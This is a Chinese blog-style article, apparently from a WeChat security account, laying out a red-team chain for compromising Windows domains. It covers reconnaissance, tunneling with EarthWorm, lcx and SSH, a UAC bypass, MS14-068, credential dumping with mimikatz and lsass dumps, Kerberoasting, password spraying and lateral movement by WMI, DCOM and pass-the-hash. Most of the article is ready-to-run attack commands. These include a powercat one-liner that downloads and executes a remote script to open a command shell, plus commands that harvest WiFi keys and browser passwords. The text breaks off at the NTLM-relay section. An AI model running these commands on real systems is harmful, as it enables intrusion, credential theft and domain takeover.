原文地址：http://mp.weixin.qq.com/s?__biz=Mzg5NDgzNjU4Mw==&mid=2247491017&idx=1&sn=7df16c055600ebe2ca30cbea4127ce0f&chksm=c018d7c1f76f5ed7eec52ff7772bf4ed72cf2508c588824a96a7d0dc08816c9035630ebd1445

# 16 Windows 内网渗透全链路：从信息收集到拿下域控的七个环节

公众号：菜鸟学安全 | 作者：炫彩之星 | 发布时间：2026-12-02 08:30

![封面图](16_Windows_内网渗透全链路：从信息收集到拿下域控的七个环节_img_01.jpg)


![](16_Windows_内网渗透全链路：从信息收集到拿下域控的七个环节_img_02.png)

企业往往在外网布置重兵把守，内网防护却相对千疮百孔。所以渗透高手大多不从正面硬刚防火墙，而是通过员工电脑、外网服务、职场 WiFi 这些口子先进内网，再发起内网渗透。而国内外红队工具和攻防演练，绝大多数以打 Windows 域为主——原因很简单：域控拥有「上帝权限」，控制它就能控制域内所有员工电脑，进而借用合法身份拿数据。

这篇以红队攻击视角，把 Windows 内网渗透的完整链路拆成七环：信息收集、传输通道、权限提升、密码获取、横向移动、域维权、免杀处理。每一环都写清手法、命令和原理，能直接照着复现。

写这篇的目的不是教人打人，而是「以攻促防」——知道每一环怎么被打穿，才知道防护该补在哪。内容较长，建议收藏了慢慢看，也可以按需跳读。

## 一、信息收集：先摸清地图，再动手

攻陷一台机器后，不要一上来就抓密码、扫内网——如果网内有 IDS 之类的设备，很容易触发告警，把刚拿到的权限丢掉。先安静地收集信息，这一步做得越细，后面越省力。

**1. SPN 扫描。** SPN（服务主体名称）是 Kerberos 认证的必要信息，所以扫 SPN 就能快速找出内网注册了哪些服务，而且比端口扫描隐蔽得多——不会产生大量探测流量。常用工具有 setspn、GetUserSPNs.vbs 和 Rubeus。

利用 Windows 自带的 setspn，普通域用户权限就能执行：

```
setspn -T domain.com -Q */*
```

![setspn 扫描结果](16_Windows_内网渗透全链路：从信息收集到拿下域控的七个环节_img_03.png)

从截图里能清楚看到 DCServer 上运行着 DNS 服务。如果网内有 MSSQL，SPN 扫描同样能扫出来。

用 GetUserSPNs.vbs 也能拿到 SPN 结果：

![GetUserSPNs.vbs 获取 SPN](16_Windows_内网渗透全链路：从信息收集到拿下域控的七个环节_img_04.png)

Rubeus 是 Harmj0y 开发的 Kerberos 测试工具，用它查看哪些域用户注册了 SPN，同时也为后面的 Kerberoasting 做准备：

![Rubeus 查看注册 SPN 的域用户](16_Windows_内网渗透全链路：从信息收集到拿下域控的七个环节_img_05.png)

**2. 端口连接。**`netstat -ano` 看本机的通信情况，从端口和 IP 能推出不少东西：

• 如果是**入流量**：可能是跳板机 / 堡垒机、管理员 PC 的来源 IP、本地 Web 应用端口

• 如果是**出流量**：可能是 redis、mysql、mssql 等敏感端口，或 API 端口

**3. 配置文件。** 一个正常 Web 应用必然存着数据库账号密码，配置文件就是宝藏。用 findstr 找含 password 的文件：

```
cd /web
findstr /s /m "password" *.*
```

常见应用的默认配置路径：

```
Tomcat:  CATALINA_HOME/conf/tomcat-users.xml
Apache:  /etc/httpd/conf/httpd.conf
Nginx:   /etc/nginx/nginx.conf
Wdcp:    /www/wdlinux/wdcp/conf/mrpw.conf
MySQL:   mysql\data\mysql\user.MYD
```

**4. 用户信息。** 收集域内用户，才能锁定高权限目标、定位域控。普通域用户权限即可：

```
net user /domain                              # 查看域用户
net group "domain admins" /domain             # 查看域管理员
net group "domain controllers" /domain        # 查看域控制器
net time /domain                              # 快速定位域控 IP（一般是 DNS/时间服务器）
```

![查看域用户](16_Windows_内网渗透全链路：从信息收集到拿下域控的七个环节_img_06.png)

![查看域管理员](16_Windows_内网渗透全链路：从信息收集到拿下域控的七个环节_img_07.png)

![net time /domain 定位域控](16_Windows_内网渗透全链路：从信息收集到拿下域控的七个环节_img_08.png)

![域控时间返回](16_Windows_内网渗透全链路：从信息收集到拿下域控的七个环节_img_09.png)

```
nslookup -type=all_ldap._tcp.dc._msdcs.jumbolab.com
```

![nslookup 查询 LDAP 记录](16_Windows_内网渗透全链路：从信息收集到拿下域控的七个环节_img_10.png)

![查看域控制器](16_Windows_内网渗透全链路：从信息收集到拿下域控的七个环节_img_11.png)

**5. 内网主机发现。** 几条命令就能把内网机器摸出来：

```
net view                                          :: 查看共享资料
arp -a                                            :: 查看 ARP 表
type c:\Windows\system32\drivers\etc\hosts        :: Windows 看 hosts
cat /etc/hosts                                    :: Linux 看 hosts
ipconfig /displaydns                              :: 查看 DNS 缓存
```

![ipconfig /displaydns 查看 DNS 缓存](16_Windows_内网渗透全链路：从信息收集到拿下域控的七个环节_img_12.png)

也可以用 nmap、nbtscan 这类工具批量扫：

![nmap / nbtscan 扫描内网](16_Windows_内网渗透全链路：从信息收集到拿下域控的七个环节_img_13.png)

**6. 会话收集。** 看管理员登录过哪些机器、机器被谁登录过，攻击目标一下就清晰了。核心是 `NetSessionEnum` 这个 API，用 PowerView 演示：

```
# 查看域用户登录过哪些机器
# 查看机器被哪些用户登录过
```

![PowerView 查看域用户登录过的机器](16_Windows_内网渗透全链路：从信息收集到拿下域控的七个环节_img_14.png)

![PowerView 查看机器被哪些用户登录过](16_Windows_内网渗透全链路：从信息收集到拿下域控的七个环节_img_15.png)

拿到这些信息后，就针对域管本人、或者正登录着域管的机器下手——拿下它们，就等于拿到了登录域控的钥匙。

**7. 凭据收集。** 很多常用软件会把密码存在注册表里，抓到后按对应算法解密即可。远程连接凭据先看这个：

```
cmdkey /list
```

Navicat 各数据库的注册表位置：

```
MySQL:      HKEY_CURRENT_USER\Software\PremiumSoft\Navicat\Servers<连接名>
MariaDB:    HKEY_CURRENT_USER\Software\PremiumSoft\NavicatMARIADB\Servers<连接名>
MongoDB:    HKEY_CURRENT_USER\Software\PremiumSoft\NavicatMONGODB\Servers<连接名>
MSSQL:      HKEY_CURRENT_USER\Software\PremiumSoft\NavicatMSSQL\Servers<连接名>
Oracle:     HKEY_CURRENT_USER\Software\PremiumSoft\NavicatOra\Servers<连接名>
PostgreSQL: HKEY_CURRENT_USER\Software\PremiumSoft\NavicatPG\Servers<连接名>
SQLite:     HKEY_CURRENT_USER\Software\PremiumSoft\NavicatSQLite\Servers<连接名>
```

终端工具的会话文件：

```
SecureCRT（xp/2003）:      C:\Documents and Settings\USERNAME\Application Data\VanDyke\Config\Sessions
SecureCRT（win7/2008+）:   C:\Users\USERNAME\AppData\Roaming\VanDyke\Config\Sessions
Xshell 5:                  %userprofile%\Documents\NetSarang\Xshell\Sessions
Xshell 6:                  %userprofile%\Documents\NetSarang Computer\6\Xshell\Sessions
WinSCP:                    HKCU\Software\Martin Prikryl\WinSCP 2\Sessions
```

VNC 的密码：

```
RealVNC:   HKEY_LOCAL_MACHINE\SOFTWARE\RealVNC\vncserver  → Password
TightVNC:  HKEY_CURRENT_USER\Software\TightVNC\Server      → Password / PasswordViewOnly
TigerVNC:  HKEY_LOCAL_USER\Software\TigerVNC\WinVNC4       → Password
UltraVNC:  C:\Program Files\UltraVNC\ultravnc.ini          → passwd / passwd2
```

**8. DPAPI。** 微软从 Windows 2000 起提供的「数据保护接口」，包含加密函数 `CryptProtectData` 与解密函数 `CryptUnprotectData`。作用范围包括 Outlook 客户端密码、Windows Credential 凭据、Chrome 保存的密码、IE 密码等。

DPAPI 用的是对称加密，密钥存在 Master Key Files 里，路径一般是 `%APPDATA%\Microsoft\Protect\{SID}\{GUID}`。只要能用用户密码 / Hash 或域备份密钥解开主密钥，就能解密它保护的所有数据。

用 mimikatz 可以自动化完成：

```
:: 解密 Chrome 密码
mimikatz dpapi::chrome /in:"%localappdata%\Google\Chrome\User Data\Default\Login Data" /unprotect

:: 解密 Credential
mimikatz vault::cred /patch
```

**9. 域信任。** 信任关系是域与域之间的桥梁，建立之后两个域可以互相管理、跨网分配资源，等于攻击面翻倍。查信任关系：

```
nltest /domain_trusts
```

![nltest 查看域信任](16_Windows_内网渗透全链路：从信息收集到拿下域控的七个环节_img_16.png)

结果显示 `child.jumbolab.com` 和 `jumbolab.com` 是双向信任——了解这一层，后面的跨域攻击才有方向。

**10. 域传送。** 存在域传送漏洞时，能直接把整个域的解析记录拉下来。拿到解析记录后对网络结构认知更清楚：www 解析到 DMZ、mail 解析到核心区，各区域边界一目了然。

```
:: Windows
nslookup -type=ns domain.com
nslookup
server dns.domain.com
ls domain.com
```

```
# Linux
dig @dns.domain.com axfr domain.com
```

**11. DNS 记录获取。** 收集 DNS 记录能快速定位机器和网站，工具有 Dnscmd 和 PowerView。

在 Windows Server 上：

```
Dnscmd . /ZonePrint jumbolab.com
Dnscmd . /EnumRecords jumbolab.com .
```

![Dnscmd 查看区域信息](16_Windows_内网渗透全链路：从信息收集到拿下域控的七个环节_img_17.png)

![Dnscmd 枚举记录](16_Windows_内网渗透全链路：从信息收集到拿下域控的七个环节_img_18.png)

非 Windows Server 上用 PowerView：

```
Import-Module .\PowerView.ps1
Get-DNSRecord -ZoneName jumbolab.com
```

![PowerView 获取 DNS 记录](16_Windows_内网渗透全链路：从信息收集到拿下域控的七个环节_img_19.png)

**12. WiFi 密码。** 一条命令把连过的 WiFi 密码全捞出来：

```
for /f "skip=9 tokens=1,2 delims=:" %i in ('netsh wlan show profiles') do @echo %j | findstr -i -v echo | netsh wlan show profiles %j key=clear
```

**13. GPP。** 分发组策略时，域控的 SYSVOL 目录下会生成 GPP 配置的 xml。如果配置组策略时填了密码，里面就存着加密过的账号密码——而这些密码往往就是管理员密码。

xml 里的密码是 AES 加密的，密钥微软早就公开了，用脚本直接解：

```
Get-GPPPassword.ps1
```

域用户的登录脚本目录里也常放着敏感文件：

```
\\domain\Netlogon
```

**14. Seatbelt。** 自动化信息收集工具，能捞的东西很多：Chrome 历史记录、用户信息等。

![Seatbelt 收集信息](16_Windows_内网渗透全链路：从信息收集到拿下域控的七个环节_img_20.png)

有了 Chrome 浏览历史，就知道这个用户访问过哪些内部站点，摸内网资产事半功倍。

**15. BloodHound。** 自动化梳理用户、计算机、组织架构，还能算出最快的攻击路径。但自动化意味着告警——执行时会在内网设备上产生大量日志，按需使用。

```
SharpHound.exe -c all
```

跑完会生成一个 zip，名字类似 `20200526201154_BloodHound.zip`。导入 BloodHound 后可以做可视化分析：

![BloodHound 可视化分析](16_Windows_内网渗透全链路：从信息收集到拿下域控的七个环节_img_21.png)

最常用的功能是找「通往域控的最短路径」：

![查询最短攻击路径](16_Windows_内网渗透全链路：从信息收集到拿下域控的七个环节_img_22.png)

![拿下 hand 用户即可拿到域控](16_Windows_内网渗透全链路：从信息收集到拿下域控的七个环节_img_23.png)

上图的意思是：只要拿下 hand 这个用户，就能一路走到域控。

**16. Exchange。** Exchange 一般在域内核心位置，甚至直接装在域控上——所以 Exchange 的漏洞要重点关注，拿下 Exchange，域控也就不远了。

**邮箱用户密码爆破。** 用 ruler 打 OWA 接口：

```
./ruler --domain targetdomain.com brute --users /path/to/user.txt --passwords /path/to/passwords.txt
```

ruler 会自动找可爆破的 OWA 接口，例如：

```
https://autodiscover.targetdomain.com/autodiscover/autodiscover.xml
```

EWS 接口同样存在被暴力破解的风险：

```
https://mail.targetdomain.com/ews
```

**通讯录收集。** 拿到一个邮箱账号后，用 MailSniper 抓通讯录，再拿通讯录里的账号继续试弱口令——但密码次数千万别多，很容易触发域用户锁定：

```
Get-GlobalAddressList -ExchHostname mail.domain.com -UserName domain\username -Password Fall2016 -OutFile global-address-list.txt
```

**拿下 Exchange 后的信息收集。** 可以查所有邮箱用户、导出邮件：

```
# 获取所有邮箱用户
Get-Mailbox

# 导出邮件
New-MailboxexportRequest -mailbox username -FilePath ("\\localhost\c$\test\username.pst")
```

也可以走 Web 口导出，登录 `https://mail.domain.com/ecp/`。导出动作会留记录，能查到也能删：

```
Get-MailboxExportRequest                                                    # 查看导出记录
Remove-MailboxExportRequest -Identity 'username\mailboxexport' -Confirm:$false   # 删除导出记录
```

## 二、传输通道：把路先修通

信息收集完，为了方便后续操作，一般要先建通道，甚至是多级跳板。

**1. 先判断能不能出网。** 分别试 ICMP 和 HTTP、DNS：

```
ping / icmp
curl / http
nslookup / dns
```

**2. netsh 端口转发。** Windows 自带，本来用于改网络配置，也能拿来转发端口。A 机器执行：

```
netsh interface portproxy add v4tov4 listenport=5555 connectport=3389 connectaddress=192.168.1.1 protocol=tcp
```

之后 B 机器访问 A 的 5555，就等于访问 192.168.1.1 的 3389。

**3. SSH 隧道。** ssh 不只是登录 Linux，还能做代理和转发。

开 socks 代理：

```
ssh -qTfnN -D 1111 root@1.1.1.1
```

输入 1.1.1.1 的密码后，本地用 proxychains 连本机 1111 的 socks5，即可代理 1.1.1.1 的网络。

本地转发（A 能访问 B 且能出网，B 能访问 C 但不能出网）：

```
ssh -CNfg -L 2121:CIP:21 root@BIP
```

访问 A 的 2121 即访问 C 的 21。

远程转发（控制 A，A 能访问 B）：

```
ssh -CNfg -R 2121:BIP:21 root@hackervps
```

访问黑客 VPS 的 2121 即访问 B 的 21。

**4. reGeorg。** 开源 socks 代理，专门解决机器不出网的情况——用 HTTP 代理进内网。按网站支持的语言把对应的 `tunnel.xx` 传上去，访问显示 `Georg says, 'All seems fine'` 就说明通了。

```
python reGeorgSocksProxy.py -p 9999 -u http://1.1.1.1:8080/tunnel.xx
```

本地用 proxychains 连 9999 的 socks5，即可代理 1.1.1.1 的网络。

**5. EarthWorm。** 用于架设 SOCKS v5 代理，标准 C 开发，跨平台转接，适合复杂网络环境。四种典型用法：

受害机器有外网 IP 且可直连：

```
./ew -s ssocksd -l 8888
```

本地连对方 8888 的 socks5，即可代理对方网络。

控制 A，A 能访问 B，通过 A 访问 B——自己的 VPS 上执行：

```
./ew -s rcsocks -l 1080 -e 8888
```

对方机器执行：

```
./ew -s rssocks -d yourvpsip -e 8888
```

之后连 VPS 的 1080 端口，即可代理受害机器的网络。

控制 A、B，A 有外网 IP，通过 A 用 B 的流量访问 C：

```
# B 机器
./ew -s ssocksd -l 9999

# A 机器
./ew -s lcx_tran -l 1080 -f BIP -g 9999
```

控制 A、B，A 没有外网 IP——自己的 VPS 执行：

```
./ew -s lcx_listen -l 1080 -e 8888
```

B 机器执行：

```
./ew -s ssocksd -l 9999
```

A 机器执行：

```
./ew -s lcx_slave -d vpsip -e 8888 -f BIP -g 9999
```

之后连自己 VPS 的 1080，即可代理 B 的网络。

**6. lcx。** 轻量端口转发工具，两个方向都能用。

反向转发——VPS 监听：

```
lcx.exe -listen 1111 2222
```

受害机器执行：

```
lcx.exe -slave VPSip 1111 127.0.0.1 3389
```

连 VPS 的 2222 即连受害机器的 3389。

正向转发：

```
lcx.exe -tran 1111 2.2.2.2 8080
```

访问 A 的 1111 即访问 2.2.2.2 的 8080。

**7. powercat。** PowerShell 版的 nc，可本地执行也可远程下载执行：

```
powershell "IEX (New-Object System.Net.Webclient).DownloadString('https://raw.githubusercontent.com/besimorhino/powercat/master/powercat.ps1');powercat -l -p 8000 -e cmd"
```

远程连上去即可执行命令。嫌命令太显眼就做一次编码。

**8. MSSQL。** 目标只开 MSSQL 时，可以用它的 CLR 功能做传输通道。环境如下：

![MSSQL 通道环境](16_Windows_内网渗透全链路：从信息收集到拿下域控的七个环节_img_24.png)

工具：mssqlproxy（`github.com/blackarrowsec/mssqlproxy`）。

## 三、权限提升：administrator 也会撞墙

拿到 administrator 却发现有些命令跑不了？拿到普通域用户怎么上域控？这一节解决这两个问题。

**1. UAC 绕过。** UAC（用户账户控制）的作用是：对使用硬盘驱动器和系统文件的操作向用户请求授权，阻止恶意程序损坏系统。

![UAC 提示框](16_Windows_内网渗透全链路：从信息收集到拿下域控的七个环节_img_25.png)

绕过思路：找一个**以高权限运行、但不会弹 UAC** 的进程，用 ProcessMonitor 观察它启动时调用了哪些缺失的 DLL / 注册表键，把这些值补上，就能借它带出一个高权限进程。

这类高权限进程的图标一般带 UAC 盾牌标志：

![带 UAC 标志的高权限进程](16_Windows_内网渗透全链路：从信息收集到拿下域控的七个环节_img_26.png)

拿 win10 的 `ComputerDefaults.exe` 做例子——图标带盾牌，但双击打开并不弹 UAC：

![ComputerDefaults.exe](16_Windows_内网渗透全链路：从信息收集到拿下域控的七个环节_img_27.png)

用 ProcessMonitor 监听它，先看 `HKCU:\Software\Classes\ms-settings\Shell\Open\Command`，发现键值不存在；再看 `HKCR:\ms-settings\Shell\Open\Command\DelegateExecute`：

![ProcessMonitor 观察注册表访问](16_Windows_内网渗透全链路：从信息收集到拿下域控的七个环节_img_28.png)

把 HKCU 下的这两个键造出来，再运行 ComputerDefaults.exe，就能拿到一个绕过 UAC 的 cmd：

![绕过 UAC 拿到 cmd](16_Windows_内网渗透全链路：从信息收集到拿下域控的七个环节_img_29.png)

补一句：修改 `HKCU\Software\Classes\` 下的键值时，会同步影响 HKCR 下的同名键。

**2. MS14-068。** 只有一个普通域用户权限，就能直接拿到域控——微软已修复，补丁号 KB3011780。

先看 Kerberos 流程：

![Kerberos 认证流程](16_Windows_内网渗透全链路：从信息收集到拿下域控的七个环节_img_30.png)

```
1、域用户向 KDC 的 AS 服务，提交用自身密码加密的时间戳做预认证
2、AS 验证密码正确后，返回一张用 krbtgt 密码加密的 TGT
3、域用户拿 TGT 向 TGS 申请访问 Application Server 的票据
4、TGS 验证 TGT 后，返回用服务账号密码加密的 ST
5、域用户拿 ST 访问 Application Server
6、Application Server 验证 ST，决定是否放行
```

问题出在哪：TGT 里包含用户凭证 PAC（特权属性证书，记录用户名、用户 id、所属组）。默认 PAC 是包在 TGT 里的，但用户申请 TGT 时可以要求 `include-PAC` 为 false，让 KDC 返回不带 PAC 的 TGT；然后自己构造 PAC 放进 TGS_REQ 的 REQ_BODY，**KDC 会解密这个 PAC 并加密进一张新的 TGT**（正常应该返回 ST）返回给用户——此时这张 TGT 已经带上了伪造的 PAC，后面就是正常的 Kerberos 流程。

利用：

![MS14-068 利用](16_Windows_内网渗透全链路：从信息收集到拿下域控的七个环节_img_31.png)

```
mimikatz.exe "kerberos::ptc TGT_user@domain.ccache" exit
```

也可以用 goldenPac.py 一步做完 MS14-068 + psexec：

```
python goldenPac.py domain.com/username:password@dc.domain.com
```

## 四、密码获取：一个密码可能通全网

抓密码是渗透的必修课：管理员往往管着 N 台机器，密码却常常是同一个或有规律。抓到一台的密码，撞库撞开一片，项目可能就此结束。

**1. NTLM Hash 与 Net-NTLM Hash。** 常见的 hash 长这样：

```
Administrator:500:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
```

组成是 `user:sid:lmhash:ntlmhash`。

**LM Hash 的加密流程：**

```
1、密码长度限制为 14 个字符
2、密码全部转为大写
3、密码转为 16 进制字符串，不足 14 字节用 0 补全
4、16 进制字符串分成两个 7byte 部分
5、每部分再按 7bit 分组，每组末尾加 0 补齐
6、两组分别作为 key，对 "KGS!@#$%" 做 DES 加密
7、两组密文拼接，得到最终 LM HASH
```

LM Hash 强度不够，于是有了 **NTLM Hash**：

```
1、先把用户密码转为十六进制
2、再把十六进制字符串做 Unicode 编码
3、最后用 MD4 对 Unicode 数据做 Hash
```

Vista 之后不再支持 LM Hash，所以抓到的 hash 里 LM 部分都是 `aad3b435b51404eeaad3b435b51404ee`；做哈希传递时可以把它替换成全 0：

```
00000000000000000000000000000000
```

**NTLM 认证过程：**

![NTLM 认证过程](16_Windows_内网渗透全链路：从信息收集到拿下域控的七个环节_img_32.png)

```
1、客户端向服务端发起认证
2、服务端生成一个 16 位随机数（Challenge），明文发回客户端；同时用登录用户密码 hash 加密 Challenge，得到 Challenge1
3、客户端用同样的密码 hash 加密 Challenge，得到 Challenge2（即 response），回传给服务端
4、服务端比对 Challenge1 与 response，一致则认证成功
```

response 长这样：

![response 示例](16_Windows_内网渗透全链路：从信息收集到拿下域控的七个环节_img_33.png)

它就是 net-ntlmhash。**关键区别**：ntlmhash 可以拿来做哈希传递，net-ntlmhash 不行，但可以拿来做破解和 relay。

**2. 本地用户凭据。** 本地账号的 hash 存在 `C:\Windows\System32\config`。用 reg 导出三个配置单元：

```
reg save hklm\sam sam.hive
reg save hklm\system system.hive
reg save hklm\security security.hive
```

再用 bootkey 解密取 hash：

![bootkey 解密得到 hash](16_Windows_内网渗透全链路：从信息收集到拿下域控的七个环节_img_34.png)

pwdump7 同理：

![pwdump7 导出 hash](16_Windows_内网渗透全链路：从信息收集到拿下域控的七个环节_img_35.png)

mimikatz 直接读 SAM：

```
privilege::debug
token::elevate
lsadump::sam
```

![mimikatz lsadump::sam 结果](16_Windows_内网渗透全链路：从信息收集到拿下域控的七个环节_img_36.png)

也可以从 lsass.exe 里抓：

```
privilege::debug
sekurlsa::logonpasswords
```

![sekurlsa::logonpasswords 结果](16_Windows_内网渗透全链路：从信息收集到拿下域控的七个环节_img_37.png)

Procdump + Mimikatz 组合（不必在目标上跑 mimikatz）：

```
procdump64.exe -accepteula -ma lsass.exe lsass.dmp
mimikatz.exe "sekurlsa::minidump lsass.dmp" "sekurlsa::logonPasswords full" exit
```

为什么有的机器抓不到明文密码？主要是 KB2871997 的问题：这个补丁删除了除 wdigest 之外其他 SSP 的明文凭据，而 wdigest 只能禁用。禁用方式是把 `HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\SecurityProviders\WDigest\UseLogonCredential` 改为 0。

Windows Server 2012 R2 及以上已默认集成该补丁。在 2012 R2 上测试，手动把该注册表值改为 1 再抓，发现只有 wdigest 能抓到明文：

![2012R2 上仅 wdigest 可抓明文](16_Windows_内网渗透全链路：从信息收集到拿下域控的七个环节_img_38.png)

另外，KB2871997 不只是「解决」明文密码问题，也「解决」了 PTH 问题——但它对本地 Administrator（RID 500，操作系统只认 RID 不认用户名）和本地管理员组里的域用户没有影响。

**3. 域 Hash。** 拿下域控后，可以从 `C:\Windows\NTDS\NTDS.dit` 导出所有用户 hash。因为文件被占用，要先通过卷影备份之类的方式复制出来，再用 NTDSDumpEx.exe 解析：

![NTDSDumpEx 解析 ntds.dit](16_Windows_内网渗透全链路：从信息收集到拿下域控的七个环节_img_39.png)

如果 ntds.dit 太大或网络传输不便，可以直接用 DRS 协议远程拉取：

```
mimikatz.exe privilege::debug "lsadump::dcsync /domain:jumbolab.com /all /csv" exit
```

![dcsync 远程拉取 hash](16_Windows_内网渗透全链路：从信息收集到拿下域控的七个环节_img_40.png)

有时能抓到明文、有时不能，除了 KB2871997，还有一个因素是「可逆加密」：

![可逆加密选项](16_Windows_内网渗透全链路：从信息收集到拿下域控的七个环节_img_41.png)

**4. Token 窃取。** Token 是描述进程或线程安全上下文的对象，包含关联用户的账号标识和特权。用户登录时系统校验密码、通过后生成访问 token，该用户的进程都携带这个 token。

利用思路是 `DuplicateTokenEx` 复制现有 token，再用 `CreateProcessWithToken` 以复制的 token 起新进程。效果：

![使用 SYSTEM 进程的 token](16_Windows_内网渗透全链路：从信息收集到拿下域控的七个环节_img_42.png)

反过来，降权也可以用同一套方法。

**5. Kerberoasting。** 在 KRB_TGS_REP 中，TGS 返回的 ST 是用「请求方的服务端密码」加密的。当 Kerberos 票据使用 RC4 加密时，就可以在客户端拿到 ST 后离线爆破，从而还原服务账号密码。

前面 SPN 收集中发现域用户 test 注册了 SPN，向它请求 TGS：

```
$SPNName = 'test/test'
Add-Type -AssemblyName System.IdentityModel
New-Object System.IdentityModel.Tokens.KerberosRequestorSecurityToken -ArgumentList $SPNName
```

![请求 TGS 票据](16_Windows_内网渗透全链路：从信息收集到拿下域控的七个环节_img_43.png)

用 mimikatz 导出：

```
kerberos::list /export
```

![导出票据文件](16_Windows_内网渗透全链路：从信息收集到拿下域控的七个环节_img_44.png)

再用 tgsrepcrack 爆破：

```
python tgsrepcrack.py wordlist.txt 2-40a10000-win7user@test~test-JUMBOLAB.COM.kirbi
```

![爆破出域用户密码](16_Windows_内网渗透全链路：从信息收集到拿下域控的七个环节_img_45.png)

**6. 密码喷射。** 弱口令永远改不完。可以对 SMB、3389、MSSQL 试弱口令，但注意线程和密码数量。也可以「多个账号、同一个密码」横向试。用 kerbrute：

```
kerbrute userenum -d jumbolab.com usernames.txt                # 枚举有效用户
kerbrute passwordspray -d jumbolab.com username.txt aA1234567  # 密码喷射
```

![kerbrute 枚举用户](16_Windows_内网渗透全链路：从信息收集到拿下域控的七个环节_img_46.png)

![kerbrute 密码喷射](16_Windows_内网渗透全链路：从信息收集到拿下域控的七个环节_img_47.png)

**7. LAPS。** LAPS（Local Administrator Password Solution）是为了防止「一台机器被抓、全网同密码被横移」而设计的本机管理员密码管理方案。但它也有隐患：拿下域控就能查看所有计算机的本地密码；权限配置不当时，其他用户也能看别人的本地密码。

```
Get-ADComputer computername -Properties ms-Mcs-AdmPwd | select name, ms-Mcs-AdmPwd
```

装了 LAPS 的机器，在软件列表里能看到：

![软件列表中可见 LAPS](16_Windows_内网渗透全链路：从信息收集到拿下域控的七个环节_img_48.png)

## 五、横向移动：拿着凭据去别人家

拿到账号密码后，下面这些方式都能连过去执行命令。

**5.1 常见连接方式。**

**IPC：**

```
net use \\1.1.1.1\ipc$ "password" /user:username
```

**Psexec（服务方式启动）：**

```
psexec \\target -accepteula -u username -p password cmd.exe
psexec.py jumbolab.com/administrator@172.16.127.184
```

**WMI** 三种方法。

方法一：

```
wmic /user:"jumbolab.com\win7user" /password:"password" /node:172.16.127.184 process call create "notepad"
```

方法二：

```
Invoke-WmiMethod -class win32_process -name create -argumentlist 'notepad' -ComputerName 172.16.127.184 -Credential 'jumbolab.com\win7user'
```

方法三（WMI 永久事件订阅，隐蔽性最好）：

```
$filterName   = 'BotFilter82'
$consumerName = 'BotConsumer23'
$exePath      = 'C:\Windows\System32\notepad.exe'
$Query = "SELECT * FROM __InstanceModificationEvent WITHIN 60 WHERE TargetInstance ISA 'Win32_PerfFormattedData_PerfOS_System'"

$WMIEventFilter = Set-WmiInstance -Class __EventFilter -NameSpace "root\subscription" -Arguments @{Name=$filterName;EventNameSpace="root\cimv2";QueryLanguage="WQL";Query=$Query} -ErrorAction Stop -ComputerName 172.16.127.184 -Credential 'jumbolab.com\win7user'

$WMIEventConsumer = Set-WmiInstance -Class CommandLineEventConsumer -Namespace "root\subscription" -Arguments @{Name=$consumerName;ExecutablePath=$exePath;CommandLineTemplate=$exePath} -ComputerName 172.16.127.184 -Credential 'jumbolab.com\win7user'

Set-WmiInstance -Class __FilterToConsumerBinding -Namespace "root\subscription" -Arguments @{Filter=$WMIEventFilter;Consumer=$WMIEventConsumer}
```

**Schtasks：**

```
schtasks /create /s 1.1.1.1 /u domain\Administrator /p password /ru "SYSTEM" /tn "windowsupdate" /sc DAILY /tr "calc" /F
schtasks /run /s 1.1.1.1 /u domain\Administrator /p password /tn windowsupdate
```

**AT：**

```
at \\1.1.1.1 15:15 calc
```

**SC：**

```
sc \\1.1.1.1 create windowsupdate binpath= "calc"
sc \\1.1.1.1 start windowsupdate
```

**REG：**

```
reg add \\1.1.1.1\HKLM\Software\Microsoft\Windows\CurrentVersion\Run /v myentry /t REG_SZ /d "calc"
```

**DCOM** 三种方法。

方法一（MMC20.Application）：

```
$com = [activator]::CreateInstance([type]::GetTypeFromProgID("MMC20.Application","1.1.1.1"))
$com.Document.ActiveView.ExecuteShellCommand('cmd.exe',$null,"/c calc.exe","Minimized")
```

方法二（ShellWindows）：

```
$com = [Type]::GetTypeFromCLSID('9BA05972-F6A8-11CF-A442-00A0C90A8F39',"1.1.1.1")
$obj = [System.Activator]::CreateInstance($com)
$item = $obj.item()
$item.Document.Application.ShellExecute("cmd.exe","/c calc.exe","c:\windows\system32",$null,0)
```

方法三（ShellBrowserWindow）：

```
$com = [Type]::GetTypeFromCLSID('C08AFD90-F2A1-11D1-8455-00A0C91F3880',"1.1.1.1")
$obj = [System.Activator]::CreateInstance($com)
$item = $obj.item()
$item.Document.Application.ShellExecute("cmd.exe","/c calc.exe","c:\windows\system32",$null,0)
```

**WINRM：**

```
winrs -r:http://1.1.1.1:5985 -u:Administrator -p:password "whoami"
winrs -r:http://dcserver.jumbolab.com:5985 -u:jumbolab\administrator -p:password "whoami"
```

![winrs 执行结果](16_Windows_内网渗透全链路：从信息收集到拿下域控的七个环节_img_49.png)

**5.2 PTH（哈希传递）。** 没有明文密码、只有 hash 时用。

**impacket 套件**（`github.com/SecureAuthCorp/impacket`）：

```
python wmiexec.py -hashes aad3b435b51404eeaad3b435b51404ee:518b98ad4178a53695dc997aa02d455c domain/administrator@1.1.1.1 "whoami"

psexec.exe -hashes aad3b435b51404eeaad3b435b51404ee:518B98AD4178A53695DC997AA02D455C domain/administrator@1.1.1.1 "whoami"

smbexec.exe -hashes aad3b435b51404eeaad3b435b51404ee:CCEF208C6485269C20DB2CAD21734FE7 domain/administrator@1.1.1.1 "whoami"
```

**Invoke-TheHash 套件**（`github.com/Kevin-Robertson/Invoke-TheHash/`）：

```
Invoke-WMIExec -Target 1.1.1.1 -Domain test.local -Username username -Hash 7ECFFFF0C3548187607A14BAD0F88BB1 -Command "calc.exe" -verbose

Invoke-SMBExec -Target 1.1.1.1 -Domain test.local -Username username -Hash 7ECFFFF0C3548187607A14BAD0F88BB1 -Command "calc.exe" -verbose
```

![Invoke-TheHash 执行效果](16_Windows_内网渗透全链路：从信息收集到拿下域控的七个环节_img_50.png)

**mimikatz：**

```
privilege::debug
sekurlsa::pth /user:test1 /domain:test.local /ntlm:7ECFFFF0C3548187607A14BAD0F88BB1
```

![sekurlsa::pth 弹出 cmd](16_Windows_内网渗透全链路：从信息收集到拿下域控的七个环节_img_51.png)

装了 KB2871997 之后，还能用 AES-256 密钥做传递：

```
privilege::debug
sekurlsa::ekeys
sekurlsa::pth /user:test1 /domain:test.local /aes256:<aes256key>
```

**5.3 NTLM-Relay。** 前面的都是「主动打」——主动去连别人。反过来的思路是「被动等」：别人访问我们、或者无感知地访问时，我们能做什么？

实验环境：

```
